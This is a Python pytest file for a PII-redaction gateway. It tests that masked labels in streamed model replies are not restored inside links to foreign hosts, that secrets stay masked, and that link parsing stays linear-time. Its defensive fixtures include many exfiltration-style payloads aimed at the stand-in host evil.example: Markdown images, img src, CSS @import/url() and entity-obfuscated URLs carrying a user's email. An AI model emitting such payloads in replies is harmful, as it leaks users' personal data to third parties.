"""Восстановление ответа для ключа client (план 2026-11-22, Task 4; спецификация Studio 6.2 п. 5–6): аргументы
инструментов из X-Cleaner-Hold-Tools — как прислала модель, остальные — точно; в тексте для браузера замены внутри
адресов чужих узлов не восстанавливаются (FR-7.8), секреты — метками (FR-7.7), отдаваемый текст монотонен.
Ключи агентов (provider:…) — по прежним правилам (FR-14.7). Данные вымышленные."""
import json
import random

import httpx
import pytest

from cleaner.core.agent import stream as stream_module
from cleaner.core.agent.chat import ChatStream
from cleaner.core.agent.stream import DeltaRestorer
from cleaner.core import restore as restore_module
from cleaner.core.restore import originals
from tests.test_agent_chat import Gateway, calls_of, chat, chunk, content_of, fake, run, stub  # noqa: F401 — фикстуры
from tests.test_agent_client import TASK, Client, sse

PERSON = "Ивану Петрову"
EMAIL = "Ivan.Petrov@Contoso.RU"


@pytest.fixture
def gw(repo, engines, clock) -> Client:
    return Client(repo, engines, clock)


def tool_call(index: int, call_id: str, name: str, arguments: dict) -> list[dict]:
    raw = json.dumps(arguments, ensure_ascii=False)
    return [
        chunk({"role": "assistant", "tool_calls": [{"index": index, "id": call_id, "type": "function",
                                                    "function": {"name": name, "arguments": ""}}]}),
        *(chunk({"tool_calls": [{"index": index, "function": {"arguments": raw[i:i + 5]}}]}) for i in range(0, len(raw), 5)),
    ]


def text_chunks(text: str, size: int = 4) -> list[dict]:
    return [chunk({"content": text[i:i + size]}) for i in range(0, len(text), size)]


def received(body: bytes) -> tuple[str, dict[str, str]]:
    """Текст и аргументы вызовов по имени — склейка частей, которые получила Studio."""
    text, names, arguments = "", {}, {}
    for line in body.decode("utf-8").split("\n\n"):
        if not line.startswith("data: ") or line == "data: [DONE]":
            continue
        for choice in json.loads(line[6:]).get("choices") or ():
            delta = choice.get("delta") or {}
            text += delta.get("content") or ""
            for call in delta.get("tool_calls") or ():
                function = call.get("function") or {}
                if function.get("name"):
                    names[call["index"]] = function["name"]
                arguments[call["index"]] = arguments.get(call["index"], "") + (function.get("arguments") or "")
    return text, {names[index]: value for index, value in arguments.items()}


HOLD = {"x-cleaner-hold-tools": "web_search"}


# --- аргументы инструментов ------------------------------------------------------------------------------------------


def test_held_tool_arguments_come_back_as_sent(gw):
    gw.provider = lambda request: sse(
        *tool_call(0, "call_1", "web_search", {"query": "<PERSON_1> адрес"}),
        *tool_call(1, "call_2", "mcp_3_0", {"who": "<PERSON_1>"}),
        chunk({}, "tool_calls"),
    )
    reply = gw.run(change=HOLD)
    assert reply.status == 200
    _, calls = received(reply.body)
    assert json.loads(calls["web_search"]) == {"query": "<PERSON_1> адрес"}     # как прислала модель
    assert json.loads(calls["mcp_3_0"]) == {"who": PERSON}                       # точное восстановление


def test_held_tool_arguments_without_stream(gw):
    gw.provider = lambda request: httpx.Response(200, json={
        "id": "c1", "object": "chat.completion", "created": 0, "model": "m",
        "choices": [{"index": 0, "finish_reason": "tool_calls", "message": {"role": "assistant", "content": None, "tool_calls": [
            {"id": "call_1", "type": "function", "function": {"name": "web_search", "arguments": '{"query": "<PERSON_1>"}'}},
            {"id": "call_2", "type": "function", "function": {"name": "mcp_3_0", "arguments": '{"who": "<PERSON_1>"}'}},
        ]}}],
    })
    reply = gw.run({"model": "m", "stream": False, "messages": [{"role": "user", "content": TASK}]}, change=HOLD)
    calls = json.loads(reply.body)["choices"][0]["message"]["tool_calls"]
    assert json.loads(calls[0]["function"]["arguments"]) == {"query": "<PERSON_1>"}
    assert json.loads(calls[1]["function"]["arguments"]) == {"who": PERSON}


def test_held_call_in_history_is_found_in_the_ledger(gw, repo):
    gw.provider = lambda request: sse(*tool_call(0, "call_1", "web_search", {"query": "<PERSON_1> адрес"}), chunk({}, "tool_calls"))
    _, calls = received(gw.run(change=HOLD).body)
    history = {"model": "m", "stream": True, "messages": [
        {"role": "user", "content": TASK},
        {"role": "assistant", "content": None, "tool_calls": [
            {"id": "call_1", "type": "function", "function": {"name": "web_search", "arguments": calls["web_search"]}},
        ]},
        {"role": "tool", "tool_call_id": "call_1", "content": "ничего не найдено"},
    ]}
    gw.provider = lambda request: sse(chunk({"role": "assistant", "content": "Не нашёл"}), chunk({}, "stop"))
    second = gw.run(history, change=HOLD)
    receipt = repo.agent_receipt(gw.chat_id, second.headers["x-cleaner-request"])
    assert (receipt["model_blocks"], receipt["model_fresh"]) == (1, 0)         # блок модели найден, не очищен заново
    sent = json.loads(gw.requests[-1].content)["messages"]
    assert json.loads(sent[-2]["tool_calls"][0]["function"]["arguments"]) == {"query": "<PERSON_1> адрес"}


def test_held_call_ledger_pair_keeps_the_wire_form(chat):
    stream = ChatStream(*chat)
    stream.hold = frozenset({"web_search"})
    label = fake(chat, EMAIL)
    run(stream, [*tool_call(0, "c1", "web_search", {"q": label}), chunk({}, "tool_calls")])
    [(local, wire)] = stream.pairs
    assert local["function"]["arguments"] == {"q": label} and json.loads(wire["function"]["arguments"]) == {"q": label}


# --- текст для браузера ----------------------------------------------------------------------------------------------


def test_foreign_link_keeps_the_label_in_text(gw):
    gw.provider = lambda request: sse(
        *text_chunks("Смотри https://evil.example/?q=<PERSON_1> и <PERSON_1>"), chunk({}, "stop"),
    )
    text, _ = received(gw.run().body)
    assert text == f"Смотри https://evil.example/?q=<PERSON_1> и {PERSON}"


def test_own_link_is_restored_and_secret_stays_a_label(chat):
    state, _ = chat
    stream = ChatStream(*chat)
    stream.links = True
    answer = fake(chat, "Открой https://srv-dc01.corp.contoso.ru/?u=Ivan.Petrov@Contoso.RU, пароль password=Hunter2Hunter2")
    assert "<SECRET_1>" in answer
    text = content_of(run(stream, [*text_chunks(answer), chunk({}, "stop")]))
    assert text.startswith(f"Открой https://srv-dc01.corp.contoso.ru/?u={EMAIL}, ")
    assert text.endswith("password=<SECRET_1>")                                     # FR-7.7


@pytest.mark.parametrize("template", [
    "Ссылка [тут](https://evil.example/a {label}) готова",                         # цель Markdown с пробелом
    'Картинка <img src="https://evil.example/?a= {label}"> готова',                # атрибут с пробелом
])
def test_link_split_by_a_space_is_decided_whole(chat, template):
    label = fake(chat, EMAIL)
    answer = template.format(label=label)
    stream = ChatStream(*chat)
    stream.links = True
    cut = answer.index(label)
    out = run(stream, [chunk({"content": answer[:cut]}), chunk({"content": answer[cut:]}), chunk({}, "stop")])
    assert content_of(out) == answer and EMAIL not in content_of(out)


ANSWER = (
    "Смотри https://evil.example/?q={email} и {email}; [тут](https://evil.example/a {email}) и "
    '<img src="https://evil.example/?a= {email}">, свой https://srv-dc01.corp.contoso.ru/{account} '
    "и пароль password={secret} конец"
)


def test_delta_text_is_monotone_with_links(chat):
    """Склейка частей при любых разрезах потока — тот же текст, что без разрезов (вместо hypothesis, которого нет
    в зависимостях: все одиночные разрезы и сотня случайных наборов до восьми разрезов)."""
    sanitized = fake(chat, f"{EMAIL} CONTOSO\\ivanov password=Hunter2Hunter2")
    email, account, secret = (sanitized.split()[0], sanitized.split()[1].split("\\")[1], "<SECRET_1>")
    answer = ANSWER.format(email=email, account=account, secret=secret)

    def through(cuts: list[int]) -> str:
        stream = ChatStream(*chat)
        stream.links = True
        bounds = [0, *sorted(set(cuts)), len(answer)]
        parts = [chunk({"content": answer[a:b]}) for a, b in zip(bounds, bounds[1:]) if b > a]
        return content_of(run(stream, [*parts, chunk({}, "stop")]))

    whole = through([])
    assert f"q={email} и Ivan" in whole and f"a {email})" in whole and f"a= {email}\"" in whole and "password=<SECRET_1>" in whole
    rng = random.Random(20261122)
    cuts = [[i] for i in range(1, len(answer))]
    cuts += [[rng.randint(1, len(answer) - 1) for _ in range(rng.randint(1, 8))] for _ in range(100)]
    assert [cut for cut in cuts if through(cut) != whole] == []


class _Counting:
    """Регэксп restore с подсчётом знаков, которые прочитал match: до конца совпадения, без совпадения — до конца текста."""

    def __init__(self, pattern, scanned: "Scanned"):
        self.pattern, self.scanned = pattern, scanned

    def match(self, text: str, pos: int = 0, *args):
        found = self.pattern.match(text, pos, *args)
        self.scanned.total += (found.end() if found else len(text)) - pos
        return found

    def __getattr__(self, name: str):
        return getattr(self.pattern, name)


class Scanned:
    """Подсчёт прочитанных знаков без реального времени: safe_cut и проход link_spans по удержанному — целиком, поиск
    конца ссылки (_LINK.match, _MD_TARGET.match, _Ahead.find) — от начала ссылки до найденного или до конца текста.
    Сумма показывает, линейна ли работа по длине ответа."""

    def __init__(self, monkeypatch):
        self.total = 0
        safe, spans, find = stream_module.safe_cut, stream_module.link_spans, restore_module._Ahead.find

        def counted_cut(text: str) -> int:
            self.total += len(text)
            return safe(text)

        def counted_spans(text: str, end: int, limit: int):
            self.total += len(text)
            return spans(text, end, limit)

        def counted_find(ahead, what: str, pos: int):
            known = ahead._found.get(what)
            cached = known is not None and known[0] <= pos and (known[1] is None or known[1] >= pos)
            found = find(ahead, what, pos)
            if not cached:                                  # ответ из памяти текста не читает
                self.total += (len(ahead.text) if found is None else found) - pos
            return found

        monkeypatch.setattr(stream_module, "safe_cut", counted_cut)
        monkeypatch.setattr(stream_module, "link_spans", counted_spans)
        monkeypatch.setattr(restore_module._Ahead, "find", counted_find)
        for name in ("_LINK", "_MD_TARGET"):
            monkeypatch.setattr(restore_module, name, _Counting(getattr(restore_module, name), self))


def feed_all(restorer: DeltaRestorer, text: str, size: int = 11) -> str:
    return "".join(restorer.feed(text[i:i + size]) for i in range(0, len(text), size)) + restorer.finish()


def test_long_unclosed_link_is_held_up_to_a_limit_then_passed_as_sent(chat, monkeypatch):
    """Ревью I4: провайдера ключа client выбирает пользователь; мегабайт после «](» разбирался заново на каждой дельте
    (квадратичное время, шлюз вставал). Теперь удержанная ссылка только копится, а сверх LINK_BYTES отдаётся как
    прислала модель — метки в ней остаются метками — до её конца (у цели Markdown — до конца строки: в ней бывают скобки
    «(b)»); дальше текст восстанавливается."""
    label = fake(chat, EMAIL)
    body = f"Смотри [тут](https://evil.example/?q={label}&" + "a" * (64 * 1024) + f"&p={label}) и {label}\nи {label}"
    scanned = Scanned(monkeypatch)
    restorer = DeltaRestorer(*chat, links=True)
    out = feed_all(restorer, body)
    assert scanned.total < 4 * len(body)
    head, _, tail = out.partition("\n")
    assert head == body.partition("\n")[0] and EMAIL not in head                     # строка ссылки — как прислала модель
    assert tail == f"и {EMAIL}"                                                      # после неё — восстановлено


def _leaks(chat) -> dict[str, str]:
    """Ответы, где каждая метка стоит внутри адреса чужого узла (повторное ревью: N1, N2, давняя утечка Task 4)."""
    label = fake(chat, EMAIL)
    escaped = label.replace("<", "&lt;").replace(">", "&gt;")
    a, big = "a" * 600, "a" * 40000
    return {
        "bare-token-600": f"See https://evil.example/{a}/{label} end",                    # N1: обрезка хвоста 512
        "bare-query-600": f"See https://evil.example/?p={a}&q={label} end",               # давняя: разрез после «=»
        "md-query-600": f"See ![x](https://evil.example/?p={a}&q={label}) end",
        "import-escaped": f'<style>@import "https://evil.example/?p={big}{escaped}";</style> end',     # N2: «;» в &lt;
        "md-parens": f"See ![x](https://evil.example/?p={big}(b)c/{label}) end",          # N2: скобки одного уровня
        "definition-space": f"See\n[1]: <https://evil.example/?p={a} {label}>\n end",     # «[1]: » отрезалось пробелом
        "definition-dest": f"See\n[my ref]:\n   //evil.example/?p={a}&q={label}\n end",   # цель на следующей строке
        "css-quoted": f"See <div style='background:url(\"https://evil.example/?p={big})c/{label}\")'> end",
        "href-single": f"<a href='https://evil.example/?p={big}&q={label}'>x</a> end",
    }


SHORT = ["bare-token-600", "bare-query-600", "md-query-600", "definition-space", "definition-dest"]
LONG = ["import-escaped", "md-parens", "css-quoted", "href-single"]          # сверх LINK_BYTES: по знаку — дольше секунды


@pytest.mark.parametrize("name, size", [(name, size) for name in SHORT for size in (1, 11)] + [(name, 11) for name in LONG])
def test_original_never_lands_in_a_foreign_link(chat, name, size):
    """FR-7.8 при пределах удержания: длинный голый адрес, ссылка сверх LINK_BYTES и ссылки, которые не кончаются на
    первом «закрывающем» знаке, не отдают оригинал ни дельтами по знаку, ни по 11 знаков."""
    body = _leaks(chat)[name]
    assert EMAIL not in originals(chat[0], chat[1], links=True)(body)               # по целому тексту — метка
    assert EMAIL not in feed_all(DeltaRestorer(*chat, links=True), body, size)


@pytest.mark.integration
def test_original_never_lands_in_a_foreign_link_at_any_cut(chat):
    """Инвариант (как перебор разрезов Task 4): ни при одном разрезе потока и ни при сотне случайных наборов разрезов
    оригинал не появляется — все метки ответа стоят внутри адресов чужих узлов."""
    label = fake(chat, EMAIL)
    escaped = label.replace("<", "&lt;").replace(">", "&gt;")
    answer = (
        f"Смотри https://evil.example/?q={label} и [тут](https://evil.example/x (b) {label}) и "
        f'<img src="https://evil.example/?a= {label}"> и <a href=\'https://evil.example/?q={label}\'>x</a>\n'
        f"[1]: <https://evil.example/ {label}>\n[2]:\n  //evil.example/{label}\n"
        f'<style>@import "https://evil.example/{escaped}"; a {{ background: url( \'https://evil.example/{label}\' ) }}</style>'
        f'\n<style>@\\69 mport "https://evil.example/?e={escaped}"; b {{ background: u\\72 l(\'https://evil.example/{label}\') }}</style>'
        f"\n<img src= &#47;&#47;evil.example/?q={label}](x y> и https://evil.example/{'a' * 520}/{label} конец"
    )
    assert EMAIL not in originals(chat[0], chat[1], links=True)(answer)

    def through(cuts: list[int]) -> str:
        restorer = DeltaRestorer(*chat, links=True)
        bounds = [0, *sorted(set(cuts)), len(answer)]
        return "".join(restorer.feed(answer[a:b]) for a, b in zip(bounds, bounds[1:]) if b > a) + restorer.finish()

    rng = random.Random(20261122)
    cuts = [[i] for i in range(1, len(answer), 11)]
    cuts += [[rng.randint(1, len(answer) - 1) for _ in range(rng.randint(2, 40))] for _ in range(100)]
    cuts.append(list(range(1, len(answer))))                                        # по знаку
    assert [cut[:3] for cut in cuts if EMAIL in through(cut)] == []


def test_closed_link_waiting_for_a_space_is_not_reparsed_per_delta(chat, monkeypatch):
    """Ревью I4 (остаток): закрытая ссылка, за которой ещё нет пробела, разбиралась заново каждой дельтой (до 511
    дельт по всей ссылке). Дельта без пробельного знака удержанное больше не разбирает."""
    head = "See [a](" + "x " * 15000 + ")"
    scanned = Scanned(monkeypatch)
    restorer = DeltaRestorer(*chat, original=lambda text: text, links=True)
    out = restorer.feed(head) + "".join(restorer.feed("y") for _ in range(500)) + restorer.feed(" end") + restorer.finish()
    assert out == head + "y" * 500 + " end"
    assert scanned.total < 8 * len(head)


@pytest.mark.parametrize("unit", ["src(/*", "@import/*", "](", "url(", 'href="'])
@pytest.mark.parametrize("shape", ["one-delta", "deltas", "spread"])
def test_link_ends_are_found_in_linear_time(chat, monkeypatch, unit, shape):
    """Повторное ревью 2, C-1: конец ссылки искался заново от каждого её начала (незакрытый комментарий CSS — до конца
    текста), и 32 КБ «src(/*» стоили 6 с. Теперь один проход, начала сверх LINK_OPENERS — до поиска концов."""
    if shape == "spread":                               # под пределом начал: 60 ссылок по 500 знаков
        body = (unit + "a" * 500) * 60 + " end"
    else:
        body = unit * (32000 // len(unit)) + " end"
    size = len(body) if shape == "one-delta" else 11
    scanned = Scanned(monkeypatch)
    out = feed_all(DeltaRestorer(*chat, original=lambda text: text, links=True), body, size)
    assert out == body
    assert scanned.total < 8 * len(body)


def test_unquoted_attribute_value_is_not_cut_from_its_name(chat):
    """Повторное ревью 2, I-1: граница отступала к началу слова-значения и вставала сразу за «src= » — значение без
    кавычек восстанавливалось отдельно. Проба рецензента: каждый разрез, по знаку и 200 случайных наборов."""
    label = fake(chat, EMAIL)
    body = f"<img src= &#47;&#47;evil.example/?q={label}](x y> end"
    assert EMAIL not in originals(chat[0], chat[1], links=True)(body)

    def through(cuts: list[int]) -> str:
        restorer = DeltaRestorer(*chat, links=True)
        bounds = [0, *sorted(set(cuts)), len(body)]
        return "".join(restorer.feed(body[a:b]) for a, b in zip(bounds, bounds[1:]) if b > a) + restorer.finish()

    rng = random.Random(7)
    cuts = [[len("<img src= "), body.index("](x") + 4], list(range(1, len(body)))]
    cuts += [[i] for i in range(1, len(body))]
    cuts += [[rng.randint(1, len(body) - 1) for _ in range(rng.randint(1, 30))] for _ in range(200)]
    assert [cut[:3] for cut in cuts if EMAIL in through(cut)] == []


@pytest.mark.parametrize("template", [
    r"Ссылка [x](https://external.example/a\(b {label}) конец",
    "![x](<https://outside.test/a) {label}>) конец",
    "![x](&#47;&#47;outside.test/((a))/{label}) конец",
    "> [a]: <https://outside.test/a {label}>\n",
    "> [a]:\n> <https://outside.test/a {label}>\n",
    r"[a\]b]: &#47;&#47;outside.test/{label}" + "\n",
    "<svg><style>p {{ background: u&#x72;l( &#47;&#47;outside.test/{label} ) }}</style></svg>",
    r"Стиль url(https://external.example/a\)b {label}) конец",
    'Стиль @import /* пример */ "https://external.example/a {label}" конец',
    r'Стиль @import "https://external.example/a \"b {label}" конец',
    '<img alt="рисунок," src="https://external.example/?q={label}"> конец',
    '<img alt=a, data="&#47;&#47;external.example/a {label}"> конец',
])
def test_link_protection_at_every_single_cut(chat, template):
    label = fake(chat, EMAIL)
    protected = template.format(label=label) + " Почта "
    body, expected = protected + label, protected + EMAIL
    assert originals(*chat, links=True)(body) == expected
    assert feed_all(DeltaRestorer(*chat, links=True), body, size=1) == expected
    for cut in range(1, len(body)):
        restorer = DeltaRestorer(*chat, links=True)
        assert restorer.feed(body[:cut]) + restorer.feed(body[cut:]) + restorer.finish() == expected, cut


@pytest.mark.parametrize("before, after", [
    ('<base href="https://external.example/{padding}"> ', '<img src="relative?q={label}"> '),
    ('[1]:{padding}', '\r\n  <https://external.example/a {label}>\n'),
    ('{padding}\n[ref', ' name]: <https://external.example/a {label}>\n'),
    ('{padding} <img sr', 'c="https://external.example/a {label}"> '),
    ('{padding} <img ', 'src="https://external.example/a {label}"> '),
    ('{padding} <img src', 'set="https://external.example/a {label}"> '),
    ('{padding} u\\72 ', 'l("https://external.example/a {label}") '),
    ('<img src="https://external.example/{padding} {label}">', ' '),
])
def test_link_protection_after_overflow(chat, before, after):
    label = fake(chat, EMAIL)
    padding = " " if before.startswith("[") else "x"
    head = before.format(padding=padding * stream_module.LINK_BYTES, label=label)
    tail = after.format(label=label) + f"Почта {label}"
    stream = ChatStream(*chat)
    stream.links = True
    out = run(stream, [chunk({"content": head}), *text_chunks(tail, 11), chunk({}, "stop")])
    assert content_of(out) == head + after.format(label=label) + f"Почта {EMAIL}"


@pytest.mark.parametrize("opener, tail", [
    ("src=", '  "https://external.example/a {label}">'),
    ("src", " = 'https://external.example/a {label}'>"),
    ("src=", " https://external.example/a?x={label}>"),
])
def test_attribute_opener_after_overflow_keeps_its_value_masked(chat, opener, tail):
    label = fake(chat, EMAIL)
    head = "<img " + opener + " " * stream_module.LINK_BYTES
    value = tail.format(label=label)
    for size in (1, 200):
        restorer = DeltaRestorer(*chat, links=True)
        out = restorer.feed(head) + feed_all(restorer, value + f" Почта {label}", size)
        assert out == head + value + f" Почта {EMAIL}"


def test_short_unclosed_link_is_still_decided_whole(chat):
    """Под пределом поведение прежнее: незакрытая ссылка держится и решается целой."""
    label = fake(chat, EMAIL)
    body = f"[тут](https://evil.example/?q={label}&" + "a" * 4096 + f") и {label}"
    assert feed_all(DeltaRestorer(*chat, links=True), body) == body.replace(f"и {label}", f"и {EMAIL}")


def test_long_tail_of_replacement_characters_is_not_held_whole(chat, monkeypatch):
    """Ревью I4, второй случай: хвост без пробелов только из знаков записи замены (провайдер шлёт мегабайт букв)
    копился целиком; теперь держатся только последние 512 знаков. Метка в конце восстанавливается."""
    label = fake(chat, EMAIL)
    body = "x" * (64 * 1024) + f" {label}"
    scanned = Scanned(monkeypatch)
    out = feed_all(DeltaRestorer(*chat), body)
    assert out == "x" * (64 * 1024) + f" {EMAIL}"
    assert scanned.total < 600 * (len(body) // 11 + 2)                              # по дельте — не больше ~512 знаков


def test_label_candidate_with_endless_spaces_is_not_held_whole(chat, monkeypatch):
    """Продолжение I4: «<» и затем пробелы без конца держались целиком как начало искажённой метки и разбирались на
    каждой дельте заново (1 МиБ — минуты). Теперь пробелов в кандидате — не больше stream.LABEL_SPACE_BYTES: дальше хвост
    отдаётся как есть, удержанное не растёт."""
    label = fake(chat, EMAIL)
    spaces = " " * (256 * 1024)
    body = "Почта <" + spaces + label[1:] + f" и {label}"
    scanned = Scanned(monkeypatch)
    out = feed_all(DeltaRestorer(*chat), body, size=1024)
    assert scanned.total < 2 * len(body)                                          # не квадрат: удержание ограничено
    assert out.startswith("Почта <" + spaces) and out.endswith(f" и {EMAIL}")


@pytest.mark.parametrize("spaces", [1, 200])
def test_label_with_spaces_inside_is_still_restored(chat, spaces):
    """Под пределом — как раньше: метка с пробелами внутри, пришедшая по знаку, восстанавливается."""
    label = fake(chat, EMAIL)
    body = f"Почта <{' ' * spaces}{label[1:-1]} > конец"
    assert feed_all(DeltaRestorer(*chat), body, size=1) == f"Почта {EMAIL} конец"


def test_agent_keys_keep_old_text_rules(chat):
    """FR-14.7: у ключей агентов ссылки восстанавливаются, вызовы — точно, hold пуст."""
    stream = ChatStream(*chat)
    assert stream.hold == frozenset() and stream.links is False
    label = fake(chat, EMAIL)
    out = run(stream, [*text_chunks(f"Смотри https://evil.example/?q={label}"),
                       *tool_call(0, "c1", "web_search", {"q": label}), chunk({}, "tool_calls")])
    assert content_of(out) == f"Смотри https://evil.example/?q={EMAIL}"
    assert json.loads(calls_of(out)[-1]["function"]["arguments"]) == {"q": EMAIL}


def test_agent_key_gateway_restores_links(repo, engines, clock, stub):
    """Тот же ответ через ключ provider:… — ссылка в тексте восстанавливается, как раньше."""
    agent = Gateway(repo, engines, clock, stub)
    stub.script.append([*text_chunks("Смотри https://evil.example/?q=<EMAIL_1> и <EMAIL_1>"), chunk({}, "stop")])
    text, _ = received(agent.send({"model": "m-1", "stream": True, "messages": [{"role": "user", "content": f"Почта {EMAIL}"}]}))
    assert text == f"Смотри https://evil.example/?q={EMAIL} и {EMAIL}"
